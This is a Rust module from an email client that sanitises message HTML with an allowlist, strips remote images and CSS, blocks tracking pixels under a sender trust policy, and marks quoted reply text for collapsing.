//! E-mail body → safe HTML for the thread view.
//!
//! Pipeline for HTML bodies:
//! 1. `ammonia` (the security boundary): allowlisted tags/attributes, no scripts, frames,
//!    forms, objects, event handlers or `javascript:` URLs; links get
//!    `target="_blank" rel="noopener noreferrer"`; an attribute filter drops remote `src`,
//!    `background` and remote/dangerous CSS in `style` attributes (see `css.rs`) and records
//!    that remote content was removed.
//! 2. A post-pass over ammonia's output (html5ever + ammonia's rcdom): sanitises `<style>`
//!    sheets, turns `cid:` images into placeholders, and marks quoted text with the class
//!    `pg-quoted` so the UI can collapse it.
//!
//! Plain-text bodies are escaped, URLs are linkified and `>` quotes are marked the same way.
//!
//! Contract for the UI (also in docs/m1-design.md, W3 notes):
//! * `.pg-quoted` — an element (or a wrapper `div`) holding quoted text; collapse them all
//!   behind one toggle.
//! * `img[data-pg-cid]` — inline image whose MIME part has that Content-ID (matches
//!   `FileRef.contentId`); `src` is a transparent 1×1 GIF until the UI swaps in the file.
//! * `.pg-plaintext` — wrapper of a converted plain-text body.
//! * `img[data-pg-remote]` — only with `RenderOpts::load_remote` (READ-3 "Load images"): a
//!   remote `<img>` kept by URL (`http(s)`, `//` → `https:`). `src` is the transparent GIF; the
//!   UI fetches the URL through the Rust image proxy (`reading::remote_image`, no cookies, no
//!   Referer, no private hosts) and swaps in a `data:` URL, so the frame CSP stays
//!   `img-src data: cid:`. Tracking pixels (width/height ≤ 2, or `display:none`) are dropped and
//!   counted in `trackers_blocked`. Remote CSS (`url()` in styles, `background=`) stays stripped
//!   in every mode.

use std::cell::Cell;
use std::collections::{HashMap, HashSet};
use std::rc::Rc;
use std::sync::Arc;

use markup5ever_rcdom::{Handle, NodeData, RcDom, SerializableHandle};
use html5ever::serialize::{SerializeOpts, serialize};
use html5ever::tendril::{StrTendril, TendrilSink};
use html5ever::{Attribute, LocalName, QualName, local_name, ns, parse_fragment};

use super::css;

pub const QUOTED_CLASS: &str = "pg-quoted";
pub const TRANSPARENT_GIF: &str = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Sanitized {
    pub html: String,
    pub has_remote_content: bool,
    /// Remote images were kept as `img[data-pg-remote]` (READ-3, `RenderOpts::load_remote`).
    pub remote_loaded: bool,
    /// Remote tracking pixels dropped in load-remote mode.
    pub trackers_blocked: u32,
}

/// Per-render options. The default is the safe path: every remote reference is removed.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct RenderOpts {
    /// READ-3: keep remote `<img>` URLs as `data-pg-remote` placeholders for the image proxy.
    pub load_remote: bool,
}

/// READ-3: which messages render with remote images (see `reading` for the settings and
/// `reading::trust` for "people you know").
#[derive(Debug, Clone, Default, PartialEq)]
pub struct RemotePolicy {
    /// `reading.remoteImages = "allow"`.
    pub all: bool,
    /// `reading.remoteImages = "trusted"` (the default): load for people you know (`trust`).
    pub trusted: bool,
    /// `reading.imageAllowSenders` (lower-case addresses; shared, built once per settings change).
    pub senders: Arc<HashSet<String>>,
    /// `reading.imageBlockSenders` (lower-case addresses): never, whatever else says so, except
    /// an explicit "Load images" for the message.
    pub block: Arc<HashSet<String>>,
    /// The organisation / frequent-correspondent rules (used when `trusted`).
    pub trust: crate::reading::trust::Trust,
    /// "Load images" for this render (message ids).
    pub messages: HashSet<String>,
}

impl RemotePolicy {
    /// Why this message loads remote images: "message" | "sender" | "global" | "org" |
    /// "frequent" | "self"; None = blocked. `placement`: Reply-To, Spam / Trash, Sent evidence
    /// (the people-you-know guards, `reading::trust::Trust::reason`). Hash lookups only, no
    /// I/O: this is the per-message cost on thread open.
    pub fn reason(&self, message_id: &str, from: Option<&str>, placement: &crate::reading::trust::Placement) -> Option<&'static str> {
        if self.messages.contains(message_id) {
            return Some("message");
        }
        let from = from.map(|f| f.trim().to_ascii_lowercase());
        let from = from.as_deref().filter(|f| !f.is_empty());
        if from.is_some_and(|f| self.block.contains(f)) {
            None
        } else if from.is_some_and(|f| self.senders.contains(f)) {
            Some("sender")
        } else if self.all {
            Some("global")
        } else if self.trusted {
            from.and_then(|f| self.trust.reason(f, placement))
        } else {
            None
        }
    }

    /// The sender is on the block list ("Never load images from …").
    pub fn sender_blocked(&self, from: Option<&str>) -> bool {
        !self.block.is_empty() && from.is_some_and(|f| self.block.contains(&f.trim().to_ascii_lowercase()))
    }
}

/// Render a `MessageBody.value` for display. `plaintext` is `Message.data.plaintext`.
pub fn render_body(body: &str, plaintext: bool) -> Sanitized {
    render_body_with(body, plaintext, RenderOpts::default())
}

pub fn render_body_with(body: &str, plaintext: bool, opts: RenderOpts) -> Sanitized {
    if plaintext {
        Sanitized { html: plaintext_to_html(body), has_remote_content: false, remote_loaded: false, trackers_blocked: 0 }
    } else {
        sanitize_html_with(body, opts)
    }
}

// ------------------------------------------------------------------ ammonia stage

const TAGS: &[&str] = &[
    "a", "abbr", "acronym", "address", "area", "article", "aside", "b", "bdi", "bdo", "big",
    "blockquote", "br", "caption", "center", "cite", "code", "col", "colgroup", "dd", "del",
    "details", "dfn", "div", "dl", "dt", "em", "figcaption", "figure", "font", "footer", "h1",
    "h2", "h3", "h4", "h5", "h6", "header", "hr", "i", "img", "ins", "kbd", "li", "main", "map",
    "mark", "nav", "ol", "p", "pre", "q", "rp", "rt", "ruby", "s", "samp", "section", "small",
    "span", "strike", "strong", "style", "sub", "summary", "sup", "table", "tbody", "td",
    "tfoot", "th", "thead", "time", "tr", "tt", "u", "ul", "var", "wbr",
];

/// Removed together with their content.
const CLEAN_CONTENT_TAGS: &[&str] = &[
    "script", "title", "template", "iframe", "object", "embed", "applet", "noembed", "noframes",
    "frameset", "xmp", "select", "textarea", "button", "head", "svg", "math",
];

const GENERIC_ATTRS: &[&str] = &[
    "align", "alt", "bgcolor", "border", "cellpadding", "cellspacing", "class", "color", "cols",
    "colspan", "dir", "face", "headers", "height", "hspace", "id", "lang", "nowrap", "role",
    "rows", "rowspan", "scope", "size", "span", "start", "style", "summary", "title", "type",
    "valign", "vspace", "width", "datetime", "abbr", "background", "reversed", "open",
];

thread_local! {
    static REMOTE: Cell<bool> = const { Cell::new(false) };
    static LOAD_REMOTE: Cell<bool> = const { Cell::new(false) };
    static BUILDER: ammonia::Builder<'static> = make_builder();
}

fn flag_remote() {
    REMOTE.with(|r| r.set(true));
}

fn is_remote_url(v: &str) -> bool {
    let v = v.trim_start().to_ascii_lowercase();
    v.starts_with("http:") || v.starts_with("https:") || v.starts_with("//") || v.starts_with("ftp:")
}

fn make_builder() -> ammonia::Builder<'static> {
    let mut b = ammonia::Builder::empty();
    let tag_attrs: HashMap<&'static str, HashSet<&'static str>> = [
        ("a", ["href", "name"].into_iter().collect()),
        ("img", ["src", "usemap"].into_iter().collect()),
        ("area", ["href", "shape", "coords"].into_iter().collect()),
        ("map", ["name"].into_iter().collect()),
        ("blockquote", ["cite"].into_iter().collect()),
        ("q", ["cite"].into_iter().collect()),
        ("ol", ["type"].into_iter().collect()),
        ("style", ["media"].into_iter().collect()),
    ]
    .into_iter()
    .collect();
    b.tags(TAGS.iter().copied().collect())
        .clean_content_tags(CLEAN_CONTENT_TAGS.iter().copied().collect())
        .generic_attributes(GENERIC_ATTRS.iter().copied().collect())
        .tag_attributes(tag_attrs)
        .url_schemes(["http", "https", "mailto", "tel", "cid", "data"].into_iter().collect())
        .url_relative(ammonia::UrlRelative::Deny)
        .link_rel(Some("noopener noreferrer"))
        .set_tag_attribute_value("a", "target", "_blank")
        .set_tag_attribute_value("area", "target", "_blank")
        .strip_comments(true)
        .attribute_filter(filter_attribute);
    b
}

fn filter_attribute<'u>(element: &str, attribute: &str, value: &'u str) -> Option<std::borrow::Cow<'u, str>> {
    use std::borrow::Cow;
    match attribute {
        "style" => {
            let mut remote = false;
            let s = css::sanitize_declarations(value, &mut remote);
            if remote {
                flag_remote();
            }
            if s.is_empty() { None } else { Some(Cow::Owned(s)) }
        }
        "src" | "background" => {
            let lower = value.trim().to_ascii_lowercase();
            if is_remote_url(&lower) {
                flag_remote();
                // READ-3 load-remote mode: keep `<img src>` web URLs only (post_process turns
                // them into `data-pg-remote` placeholders). Never `background=`, never ftp.
                if element == "img" && attribute == "src" && LOAD_REMOTE.with(|l| l.get()) {
                    if lower.starts_with("http:") || lower.starts_with("https:") {
                        return Some(Cow::Borrowed(value.trim()));
                    }
                    if lower.starts_with("//") {
                        return Some(Cow::Owned(format!("https:{}", value.trim())));
                    }
                }
                None
            } else if (lower.starts_with("cid:") && (element == "img" || attribute == "background"))
                || (lower.starts_with("data:image/") && !lower.starts_with("data:image/svg"))
            {
                Some(Cow::Borrowed(value))
            } else {
                None
            }
        }
        "href" => {
            let lower = value.trim().to_ascii_lowercase();
            if lower.starts_with("data:") || lower.starts_with("cid:") { None } else { Some(Cow::Borrowed(value)) }
        }
        "cite" => {
            // URL-valued but never fetched; keep only harmless web links.
            if is_remote_url(value) { Some(Cow::Borrowed(value)) } else { None }
        }
        _ => Some(Cow::Borrowed(value)),
    }
}

pub fn sanitize_html(input: &str) -> Sanitized {
    sanitize_html_with(input, RenderOpts::default())
}

pub fn sanitize_html_with(input: &str, opts: RenderOpts) -> Sanitized {
    REMOTE.with(|r| r.set(false));
    LOAD_REMOTE.with(|l| l.set(opts.load_remote));
    let cleaned = BUILDER.with(|b| b.clean(input).to_string());
    LOAD_REMOTE.with(|l| l.set(false));
    let mut remote = REMOTE.with(|r| r.get());
    let mut trackers = 0u32;
    let mut kept = 0u32;
    let html = post_process(&cleaned, &mut remote, opts, &mut trackers, &mut kept);
    Sanitized { html, has_remote_content: remote, remote_loaded: opts.load_remote && kept > 0, trackers_blocked: trackers }
}

fn is_hidden_by_style(h: &Handle) -> bool {
    get_attr(h, "style").is_some_and(|s| {
        let s: String = s.to_ascii_lowercase().chars().filter(|c| !c.is_whitespace()).collect();
        s.contains("display:none") || s.contains("visibility:hidden") || s.contains("opacity:0;") || s.ends_with("opacity:0")
    })
}

// ------------------------------------------------------------------ DOM post-pass

/// Parse a fragment. Keep the returned `RcDom` alive while using its nodes: rcdom's `Drop`
/// detaches the children of every node below the document, even ones still referenced.
fn parse(html: &str) -> RcDom {
    parse_fragment(
        RcDom::default(),
        Default::default(),
        QualName::new(None, ns!(html), local_name!("div")),
        vec![],
        false,
    )
    .one(html)
}

fn fragment_root(dom: &RcDom) -> Handle {
    dom.document.children.borrow()[0].clone()
}

fn to_string(root: &Handle) -> String {
    let mut buf = Vec::with_capacity(1024);
    let h: SerializableHandle = root.clone().into();
    let _ = serialize(&mut buf, &h, SerializeOpts::default());
    String::from_utf8(buf).unwrap_or_default()
}

fn tag(h: &Handle) -> Option<&str> {
    match &h.data {
        NodeData::Element { name, .. } => Some(&name.local),
        _ => None,
    }
}

fn get_attr(h: &Handle, attr: &str) -> Option<String> {
    match &h.data {
        NodeData::Element { attrs, .. } => {
            attrs.borrow().iter().find(|a| &*a.name.local == attr).map(|a| a.value.to_string())
        }
        _ => None,
    }
}

fn set_attr(h: &Handle, attr: &str, value: &str) {
    if let NodeData::Element { attrs, .. } = &h.data {
        let mut attrs = attrs.borrow_mut();
        if let Some(a) = attrs.iter_mut().find(|a| &*a.name.local == attr) {
            a.value = StrTendril::from(value);
        } else {
            attrs.push(Attribute {
                name: QualName::new(None, ns!(), LocalName::from(attr)),
                value: StrTendril::from(value),
            });
        }
    }
}

fn has_class(h: &Handle, needle: &str, substring: bool) -> bool {
    get_attr(h, "class").is_some_and(|c| {
        if substring { c.contains(needle) } else { c.split_ascii_whitespace().any(|t| t == needle) }
    })
}

fn add_class(h: &Handle, cls: &str) {
    let cur = get_attr(h, "class").unwrap_or_default();
    if !cur.split_ascii_whitespace().any(|t| t == cls) {
        let v = if cur.trim().is_empty() { cls.to_string() } else { format!("{} {cls}", cur.trim()) };
        set_attr(h, "class", &v);
    }
}

fn text_content(h: &Handle, out: &mut String) {
    match &h.data {
        NodeData::Text { contents } => out.push_str(&contents.borrow()),
        _ => {
            for c in h.children.borrow().iter() {
                text_content(c, out);
            }
        }
    }
}

fn parent(h: &Handle) -> Option<Handle> {
    let weak = h.parent.take();
    let p = weak.as_ref().and_then(|w| w.upgrade());
    h.parent.set(weak);
    p
}

fn new_quote_wrapper() -> Handle {
    markup5ever_rcdom::Node::new(NodeData::Element {
        name: QualName::new(None, ns!(html), local_name!("div")),
        attrs: std::cell::RefCell::new(vec![Attribute {
            name: QualName::new(None, ns!(), local_name!("class")),
            value: StrTendril::from(QUOTED_CLASS),
        }]),
        template_contents: Default::default(),
        mathml_annotation_xml_integration_point: false,
    })
}

/// Move `parent.children[from..]` into a new `div.pg-quoted` appended to `parent`.
fn wrap_tail(parent_node: &Handle, from: usize) {
    let mut children = parent_node.children.borrow_mut();
    if from >= children.len() {
        return;
    }
    let moved: Vec<Handle> = children.drain(from..).collect();
    let wrapper = new_quote_wrapper();
    for c in &moved {
        c.parent.set(Some(Rc::downgrade(&wrapper)));
    }
    *wrapper.children.borrow_mut() = moved;
    wrapper.parent.set(Some(Rc::downgrade(parent_node)));
    children.push(wrapper);
}

fn index_in_parent(p: &Handle, h: &Handle) -> Option<usize> {
    p.children.borrow().iter().position(|c| Rc::ptr_eq(c, h))
}

fn is_blank(s: &str) -> bool {
    s.chars().all(|c| c.is_whitespace() || c == '\u{a0}' || c == '\u{200b}' || c == '\u{feff}')
}

fn looks_like_tracking_pixel(h: &Handle) -> bool {
    let small = |a: &str| get_attr(h, a).is_some_and(|v| v.trim().trim_end_matches("px").parse::<u32>().is_ok_and(|n| n <= 2));
    small("width") || small("height")
}

struct Flat {
    nodes: Vec<Handle>,
    end: Vec<usize>,
}

fn flatten(root: &Handle) -> Flat {
    fn walk(h: &Handle, f: &mut Flat) {
        let i = f.nodes.len();
        f.nodes.push(h.clone());
        f.end.push(0);
        for c in h.children.borrow().iter() {
            walk(c, f);
        }
        f.end[i] = f.nodes.len();
    }
    let mut f = Flat { nodes: Vec::new(), end: Vec::new() };
    walk(root, &mut f);
    f
}

const ORIGINAL_MARKERS: &[&str] = &[
    "-----Original Message-----",
    "-------- Original message --------",
    "------ Original Message ------",
    "-------Original Message-------",
    "---Original---",
];

/// Outlook-style "everything below this point is the previous message" marker.
fn find_marker(f: &Flat) -> Option<Handle> {
    for h in &f.nodes {
        match &h.data {
            NodeData::Element { .. } => {
                if get_attr(h, "id").as_deref() == Some("divRplyFwdMsg") {
                    return Some(h.clone());
                }
                // <b>Sent:</b> … <b>To:</b> … <b>Subject:</b> header block (Outlook desktop).
                if matches!(tag(h), Some("b" | "span")) {
                    let mut t = String::new();
                    text_content(h, &mut t);
                    if matches!(t.trim(), "Sent:" | "Date:")
                        && let Some(p) = parent(h)
                    {
                        let mut seen = 0;
                        for c in p.children.borrow().iter() {
                            let mut ct = String::new();
                            text_content(c, &mut ct);
                            if matches!(ct.trim(), "To:" | "Subject:") {
                                seen += 1;
                            }
                        }
                        if seen >= 2 {
                            return Some(p);
                        }
                    }
                }
            }
            NodeData::Text { contents } => {
                let t = contents.borrow();
                let t = t.trim_start();
                if ORIGINAL_MARKERS.iter().any(|m| t.starts_with(m)) {
                    return parent(h).filter(|p| tag(p).is_some());
                }
            }
            _ => {}
        }
    }
    None
}

/// Peregrine's own reply quote before the Gmail-shaped wrapper (mail sent up to 0.2.8):
/// `<div data-peregrine-quote><div class="gmail_quote_attribution">On … wrote:</div><blockquote>`.
/// The `data-` attribute does not survive ammonia, the attribution class does: the wrapper is the
/// element whose first element child carries it, so the "On … wrote:" line collapses with the quote.
fn opens_peregrine_quote(h: &Handle) -> bool {
    tag(h) == Some("div")
        && h
            .children
            .borrow()
            .iter()
            .find(|c| tag(c).is_some())
            .is_some_and(|c| has_class(c, "gmail_quote_attribution", false))
}

/// Attribution endings ("On Mon, A wrote:"), a few common languages.
const ATTRIBUTION_ENDS: &[&str] = &["wrote:", "schrieb:", "a écrit :", "a écrit:", "escribió:", "scritto:", "escreveu:", "schreef:"];

/// Text with line breaks: `<br>` and the edges of block elements become '\n'. A newline in a
/// text node is a space (a long attribution wrapped over two source lines is still one line).
fn text_lines(h: &Handle, out: &mut String) {
    match &h.data {
        NodeData::Text { contents } => out.extend(contents.borrow().chars().map(|c| if c == '\n' || c == '\r' { ' ' } else { c })),
        NodeData::Element { name, .. } => {
            let block = matches!(
                &*name.local,
                "br" | "div" | "p" | "table" | "tr" | "ul" | "ol" | "li" | "blockquote" | "h1" | "h2" | "h3" | "h4" | "h5" | "h6" | "hr" | "pre"
            );
            if block {
                out.push('\n');
            }
            for c in h.children.borrow().iter() {
                text_lines(c, out);
            }
            if block {
                out.push('\n');
            }
        }
        _ => {
            for c in h.children.borrow().iter() {
                text_lines(c, out);
            }
        }
    }
}

/// Words an attribution line starts with ("On Mon, A wrote:", "Am …", "Le …", "El …").
const ATTRIBUTION_STARTS: &[&str] = &["on ", "am ", "le ", "el ", "il ", "em ", "op ", "den ", "på ", "w dniu "];

/// An element that is nothing but an "On … wrote:" line: one line, short, ending like an
/// attribution, and shaped like one (a client's attribution class, a leading "On"/"Am"/…, or a
/// date or an address in it). "See what the vendor wrote:" is the sender's own sentence.
fn is_attribution_line(h: &Handle) -> bool {
    let mut t = String::new();
    text_lines(h, &mut t);
    let t = t.trim_matches(|c: char| c.is_whitespace() || c == '\u{a0}');
    if t.contains('\n') || t.chars().count() > 200 {
        return false;
    }
    let lower = t.to_lowercase();
    // "… wrote:", or "Am …, schrieb A <a@b.c>:" (the address after the verb).
    let ends = ATTRIBUTION_ENDS.iter().any(|e| lower.ends_with(e))
        || (lower.ends_with(':') && ATTRIBUTION_ENDS.iter().any(|e| lower.contains(&format!(" {}", e.trim_end_matches(':').trim_end()))));
    if !ends {
        return false;
    }
    has_class(h, "gmail_attr", false)
        || has_class(h, "moz-cite-prefix", false)
        || has_class(h, "gmail_quote_attribution", false)
        || ATTRIBUTION_STARTS.iter().any(|s| lower.starts_with(s))
        || t.contains('@')
        || t.chars().any(|c| c.is_ascii_digit())
}

/// A quoted block collapses with the "On … wrote:" line right before it (Apple Mail, Outlook
/// for Mac, Thunderbird put it in a sibling element), so the line never sits alone below the
/// signature or the attachments. Only an element sibling (blank text and `<br>` skipped) that is
/// an attribution line and nothing else (`is_attribution_line`), and only when the message keeps
/// visible text of its own before it (`has_text_before`): the reader never opens onto nothing
/// but the quoted-text toggle.
fn mark_attribution(quoted: &Handle, has_text_before: impl Fn(&Handle) -> bool) {
    let Some(p) = parent(quoted) else { return };
    let Some(i) = index_in_parent(&p, quoted) else { return };
    let ch = p.children.borrow();
    for prev in ch[..i].iter().rev() {
        match &prev.data {
            NodeData::Text { contents } if is_blank(&contents.borrow()) => continue,
            NodeData::Element { name, .. } if &*name.local == "br" => continue,
            NodeData::Element { .. } => {
                if is_attribution_line(prev) && has_text_before(prev) {
                    add_class(prev, QUOTED_CLASS);
                }
                return;
            }
            _ => return,
        }
    }
}

fn mark_quotes(root: &Handle) {
    let f = flatten(root);
    let n = f.nodes.len();
    let pos: HashMap<*const markup5ever_rcdom::Node, usize> =
        f.nodes.iter().enumerate().map(|(i, h)| (Rc::as_ptr(h), i)).collect();

    // Marker region: from the marker to the end of the document.
    let marker = find_marker(&f);
    let marker_start = marker.as_ref().and_then(|m| pos.get(&Rc::as_ptr(m)).copied()).unwrap_or(n);

    // Element candidates (Gmail / Yahoo / blockquotes), before the marker region.
    let mut cands: Vec<usize> = Vec::new();
    for (i, h) in f.nodes.iter().enumerate().take(marker_start) {
        if tag(h).is_none() || i == 0 {
            continue;
        }
        if has_class(h, "gmail_quote", false)
            || has_class(h, "yahoo_quoted", true)
            || tag(h) == Some("blockquote")
            || opens_peregrine_quote(h)
        {
            cands.push(i);
        }
    }
    let mut cover = vec![0i32; n + 1];
    for &c in &cands {
        cover[c] += 1;
        cover[f.end[c]] -= 1;
    }
    cover[marker_start.min(n)] += 1;
    let mut first_meaningful: Option<usize> = None;
    let mut last_meaningful: Option<usize> = None;
    let mut depth = 0;
    for i in 0..n {
        depth += cover[i];
        if depth > 0 {
            continue;
        }
        let h = &f.nodes[i];
        let meaningful = match &h.data {
            NodeData::Text { contents } => !is_blank(&contents.borrow()),
            NodeData::Element { name, .. } => &*name.local == "img" && !looks_like_tracking_pixel(h),
            _ => false,
        };
        if meaningful {
            first_meaningful.get_or_insert(i);
            last_meaningful = Some(i);
        }
    }
    // Trailing candidates only (inline replies keep their quotes visible), outermost only.
    let mut covered_until = 0;
    for &c in &cands {
        if c < covered_until {
            continue;
        }
        // No meaningful unquoted node after this candidate (nodes inside it are covered).
        if last_meaningful.is_none_or(|lm| lm < f.end[c]) {
            add_class(&f.nodes[c], QUOTED_CLASS);
            mark_attribution(&f.nodes[c], |prev| {
                pos.get(&Rc::as_ptr(prev)).is_some_and(|&at| first_meaningful.is_some_and(|fm| fm < at))
            });
            covered_until = f.end[c];
        }
    }

    if let Some(m) = marker {
        let Some(p) = parent(&m) else { return };
        let Some(mut idx) = index_in_parent(&p, &m) else { return };
        // Include an Outlook separator <hr> (possibly behind whitespace) right before the marker.
        {
            let ch = p.children.borrow();
            let mut j = idx;
            while j > 0 {
                let prev = &ch[j - 1];
                match &prev.data {
                    NodeData::Text { contents } if is_blank(&contents.borrow()) => j -= 1,
                    NodeData::Element { name, .. } if &*name.local == "hr" => {
                        idx = j - 1;
                        break;
                    }
                    _ => break,
                }
            }
        }
        let mut node = p.clone();
        wrap_tail(&p, idx);
        // Everything after the marker's ancestors is quoted too.
        while let Some(gp) = parent(&node) {
            if let Some(i) = index_in_parent(&gp, &node) {
                let has_more = gp.children.borrow().iter().skip(i + 1).any(|c| {
                    let mut t = String::new();
                    text_content(c, &mut t);
                    !is_blank(&t) || tag(c).is_some()
                });
                if has_more {
                    wrap_tail(&gp, i + 1);
                }
            }
            node = gp;
        }
    }
}

/// `p.pg-line`: a paragraph of mail written as one `<p>` per line, with empty paragraphs
/// (`<p><br></p>`, `<p>&nbsp;</p>`) as blank lines (Peregrine before 0.2.9, Outlook web, text
/// pasted from Docs). The reading frame turns margins off on these, so "hello", a blank line and
/// "content" stay one line apart instead of three. Decided per region (the unquoted text, and
/// each collapsed quote on its own), and only where blank-line paragraphs are the writer's way of
/// spacing: at least one per three text paragraphs, or one right after the opening line ("Hi
/// Avi," then a blank). A stray `<p>&nbsp;</p>` in mail that spaces paragraphs by margins
/// (TinyMCE, CKEditor, newsletters) leaves its margins alone.
pub const LINE_CLASS: &str = "pg-line";

fn is_spacer_p(h: &Handle) -> bool {
    fn has_img(h: &Handle) -> bool {
        h.children.borrow().iter().any(|c| tag(c) == Some("img") || has_img(c))
    }
    let mut t = String::new();
    text_content(h, &mut t);
    is_blank(&t) && !has_img(h)
}

fn mark_lines(root: &Handle) {
    fn collect(h: &Handle, split: bool, cur: &mut Vec<Handle>, regions: &mut Vec<Vec<Handle>>) {
        for c in h.children.borrow().iter() {
            if tag(c).is_none() {
                continue;
            }
            if split && has_class(c, QUOTED_CLASS, false) {
                let mut r = Vec::new();
                collect(c, false, &mut r, regions);
                regions.push(r);
                continue;
            }
            if tag(c) == Some("p") {
                cur.push(c.clone());
            }
            collect(c, split, cur, regions);
        }
    }
    let mut regions = Vec::new();
    let mut own = Vec::new();
    collect(root, true, &mut own, &mut regions);
    regions.push(own);
    for ps in regions {
        let spacer: Vec<bool> = ps.iter().map(is_spacer_p).collect();
        let spacers = spacer.iter().filter(|s| **s).count();
        let text = ps.len() - spacers;
        let after_opening = spacer.len() > 1 && !spacer[0] && spacer[1];
        if spacers > 0 && (spacers * 3 >= text || after_opening) {
            for p in &ps {
                add_class(p, LINE_CLASS);
            }
        }
    }
}

fn post_process(cleaned: &str, remote: &mut bool, opts: RenderOpts, trackers: &mut u32, kept: &mut u32) -> String {
    let dom = parse(cleaned);
    let root = fragment_root(&dom);
    let f = flatten(&root);
    for h in &f.nodes {
        match tag(h) {
            Some("style") => {
                let mut text = String::new();
                text_content(h, &mut text);
                let safe = css::sanitize_stylesheet(&text, remote);
                let node = markup5ever_rcdom::Node::new(NodeData::Text {
                    contents: std::cell::RefCell::new(StrTendril::from(safe.as_str())),
                });
                node.parent.set(Some(Rc::downgrade(h)));
                *h.children.borrow_mut() = vec![node];
            }
            Some("img") => {
                if let Some(src) = get_attr(h, "src")
                    && src.len() > 4
                    && src.is_char_boundary(4)
                    && src[..4].eq_ignore_ascii_case("cid:")
                {
                    let cid = src[4..].trim().trim_start_matches('<').trim_end_matches('>').to_string();
                    set_attr(h, "data-pg-cid", &cid);
                    set_attr(h, "src", TRANSPARENT_GIF);
                } else if let Some(src) = get_attr(h, "src")
                    && is_remote_url(&src)
                {
                    // Only reachable in load-remote mode (the attribute filter drops remote
                    // URLs otherwise); the check on `opts` is defence in depth.
                    *remote = true;
                    if opts.load_remote
                        && (src.get(..6).is_some_and(|p| p.eq_ignore_ascii_case("https:"))
                            || src.get(..5).is_some_and(|p| p.eq_ignore_ascii_case("http:")))
                        && !looks_like_tracking_pixel(h)
                        && !is_hidden_by_style(h)
                    {
                        // Normalised (percent-encoded) so the value is a plain URL.
                        match url::Url::parse(src.trim()) {
                            Ok(u) if matches!(u.scheme(), "http" | "https") && u.host_str().is_some() => {
                                set_attr(h, "data-pg-remote", u.as_str());
                                *kept += 1;
                            }
                            _ => {}
                        }
                    } else if opts.load_remote {
                        *trackers += 1;
                    }
                    set_attr(h, "src", TRANSPARENT_GIF);
                }
            }
            _ => {}
        }
    }
    drop(f);
    mark_quotes(&root);
    mark_lines(&root);
    to_string(&root)
}

// ------------------------------------------------------------------ plain text

pub fn escape_html(s: &str, out: &mut String) {
    for c in s.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(c),
        }
    }
}

fn url_start(s: &str, i: usize) -> bool {
    let rest = &s[i..];
    let lower = |p: &str| rest.len() >= p.len() && rest.as_bytes()[..p.len()].eq_ignore_ascii_case(p.as_bytes());
    let boundary = i == 0 || !s[..i].chars().next_back().is_some_and(|c| c.is_alphanumeric() || c == '/' || c == '.' || c == '@');
    boundary && (lower("https://") || lower("http://") || lower("www."))
}

/// Escape a line of text and turn http(s) / www. URLs into external links.
pub fn linkify(line: &str, out: &mut String) {
    let mut last = 0;
    let mut i = 0;
    while i < line.len() {
        if !line.is_char_boundary(i) || !url_start(line, i) {
            i += 1;
            continue;
        }
        let mut end = line[i..]
            .find(|c: char| c.is_whitespace() || matches!(c, '<' | '>' | '"' | '\'' | '`'))
            .map(|e| i + e)
            .unwrap_or(line.len());
        // Trailing punctuation is usually sentence punctuation, not part of the URL.
        while end > i {
            let c = line[..end].chars().next_back().unwrap();
            let opens = line[i..end].matches('(').count();
            let closes = line[i..end].matches(')').count();
            if matches!(c, '.' | ',' | ';' | ':' | '!' | '?' | ']' | '}' | '*') || (c == ')' && closes > opens) {
                end -= c.len_utf8();
            } else {
                break;
            }
        }
        let url = &line[i..end];
        if url.len() <= 8 || url.eq_ignore_ascii_case("www.") {
            i = end.max(i + 1);
            continue;
        }
        escape_html(&line[last..i], out);
        let href = if url[..4].eq_ignore_ascii_case("www.") { format!("https://{url}") } else { url.to_string() };
        out.push_str("<a href=\"");
        escape_html(&href, out);
        out.push_str("\" target=\"_blank\" rel=\"noopener noreferrer\">");
        escape_html(url, out);
        out.push_str("</a>");
        last = end;
        i = end;
    }
    escape_html(&line[last..], out);
}

fn is_quote_line(l: &str) -> bool {
    l.trim_start().starts_with('>')
}

fn is_attribution(l: &str) -> bool {
    let t = l.trim_end();
    t.ends_with("wrote:") || t.ends_with("schrieb:") || t.ends_with("a écrit :") || t.ends_with("escribió:")
}

/// Plain text → HTML. Trailing `>`-quoted blocks (with their "On … wrote:" line) and
/// everything after an "-----Original Message-----" line become `.pg-quoted`.
pub fn plaintext_to_html(text: &str) -> String {
    let text = text.replace("\r\n", "\n").replace('\r', "\n");
    let lines: Vec<&str> = text.split('\n').collect();
    let n = lines.len();
    let mut quoted = vec![false; n];

    if let Some(m) = lines.iter().position(|l| ORIGINAL_MARKERS.iter().any(|mk| l.trim_start().starts_with(mk))) {
        quoted[m..].iter_mut().for_each(|q| *q = true);
    }
    // Walk backwards: a quote block counts when only blank lines / other quote blocks follow.
    let mut i = n;
    let mut trailing = true;
    while i > 0 {
        i -= 1;
        if quoted[i] {
            continue;
        }
        let l = lines[i];
        if is_quote_line(l) {
            let end = i;
            while i > 0 && (is_quote_line(lines[i - 1]) || lines[i - 1].trim().is_empty() && i >= 2 && is_quote_line(lines[i - 2])) {
                i -= 1;
            }
            let mut start = i;
            // Attribution line just above (optionally separated by one blank line).
            if start >= 1 && is_attribution(lines[start - 1]) {
                start -= 1;
            } else if start >= 2 && lines[start - 1].trim().is_empty() && is_attribution(lines[start - 2]) {
                start -= 2;
            }
            if trailing {
                quoted[start..=end].iter_mut().for_each(|q| *q = true);
            }
            i = start;
        } else if !l.trim().is_empty() {
            trailing = false;
        }
    }

    let mut out = String::with_capacity(text.len() + 128);
    out.push_str("<div class=\"pg-plaintext\" style=\"white-space:pre-wrap;overflow-wrap:anywhere\">");
    let mut k = 0;
    while k < n {
        let q = quoted[k];
        let start = k;
        while k < n && quoted[k] == q {
            k += 1;
        }
        // Drop the newline that separates a segment from a following block element.
        let seg = &lines[start..k];
        if q {
            out.push_str("<div class=\"pg-quoted\">");
        }
        for (j, l) in seg.iter().enumerate() {
            linkify(l, &mut out);
            if j + 1 < seg.len() {
                out.push('\n');
            }
        }
        if q {
            out.push_str("</div>");
        } else if k < n {
            // newline before a quoted block is implied by the block
        }
    }
    out.push_str("</div>");
    out
}

